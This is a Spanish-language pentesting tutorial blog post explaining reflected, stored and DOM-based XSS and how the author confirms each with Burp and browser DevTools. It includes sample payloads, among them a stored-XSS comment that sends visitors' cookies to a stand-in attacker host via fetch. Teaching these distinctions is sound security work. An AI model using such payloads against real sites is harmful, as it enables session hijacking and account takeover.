---
title: "XSS reflejado, almacenado y DOM-based: cómo distingo cada uno en la práctica"
description: "La diferencia real entre los tres tipos de XSS, cómo confirmo cada uno con Burp, y por qué el DOM-based es el que más se me suele escapar en un primer vistazo."
slug: "xss-tipos-diferencias"
category: "Vulnerabilidades"
tags: ["xss", "pentesting web", "burp suite", "fundamentos"]
date: "2026-11-11"
level: "Intermedio"
---

## Por qué la distinción importa más de lo que parece

Al principio trataba todo XSS como "lo mismo" — encuentras un punto donde se refleja tu input sin sanitizar, metes un `<script>`, listo. El problema es que cada tipo tiene un vector de persistencia y de impacto distinto, y confundirlos te hace subestimar la gravedad real de lo que encontraste (o buscar en el sitio equivocado cuando el reflejado obvio no aparece).

## XSS reflejado: el más fácil de encontrar

El payload viaja en la petición (normalmente en un parámetro GET) y se refleja directamente en la respuesta, sin guardarse en ningún sitio:

```text
http://objetivo.com/buscar?q=<script>alert(1)</script>
```

Si la página imprime el valor de `q` sin sanitizar en el HTML de respuesta, el script se ejecuta. La limitación real: solo afecta a quien haga clic en ese enlace específico con el payload incluido — necesitas que la víctima abra tú URL manipulada, normalmente vía phishing o un enlace compartido.

## XSS almacenado: el más peligroso

El payload se guarda en el servidor (una base de datos, normalmente) y se sirve a **cualquier** usuario que visite esa página después — sin necesitar un enlace especial:

```text
Comentario en un blog: <script>fetch('http://atacante.com/steal?cookie='+document.cookie)</script>
```

Si el campo de comentarios no sanitiza input, ese script queda guardado y se ejecuta contra cada visitante que vea ese comentario — incluido un administrador, lo cual puede escalar de "molestia" a "compromiso de cuenta admin" sin que la víctima haga nada fuera de lo normal.

## XSS DOM-based: el que más se me escapa

Este es el que peor detecto a primera vista, porque el payload nunca llega al servidor — todo el problema ocurre en el navegador, cuando JavaScript del lado cliente toma un dato controlable (como `location.hash` o `document.URL`) y lo inserta en el DOM sin sanitizar:

```javascript
// Código vulnerable en el propio JS de la página
document.getElementById("saludo").innerHTML = location.hash.substring(1);
```

```text
http://objetivo.com/pagina#<img src=x onerror=alert(1)>
```

Como el fragmento después del `#` (el hash) nunca se envía al servidor por diseño del protocolo HTTP, herramientas de escaneo del lado servidor no lo detectan — hay que revisar el código JavaScript cliente directamente, o usar herramientas específicas como el escáner DOM de Burp (con JavaScript habilitado en el navegador integrado) para pillarlo.

## Cómo confirmo cada uno con Burp

Para reflejado y almacenado, Burp Scanner (en su versión Pro) suele marcarlos directamente al detectar el payload reflejado en la respuesta HTTP. Para DOM-based, reviso manualmente con las DevTools del navegador buscando dónde el JS de la página lee de `location.hash`, `document.URL`, `document.referrer` o similares, y si ese valor acaba en un `innerHTML`, `document.write()` u otro sink peligroso sin pasar por sanitización.

```javascript
// Búsqueda rápida en el código fuente de sinks peligrosos
// (a mano, con Ctrl+F en las DevTools o Burp)
innerHTML
document.write
eval(
```

## El error de asumir que CSP te protege de todo

Una Content-Security-Policy bien configurada mitiga bastante XSS reflejado y almacenado, pero no es infalible contra DOM-based si la política permite `unsafe-inline` en algún punto, o si el propio código legítimo de la aplicación tiene el sink vulnerable dentro de un script ya permitido por la CSP. No doy por sentado que "hay CSP, entonces no hay XSS" sin comprobarlo — la política puede tener agujeros que la hacen menos efectiva de lo que parece a primera vista.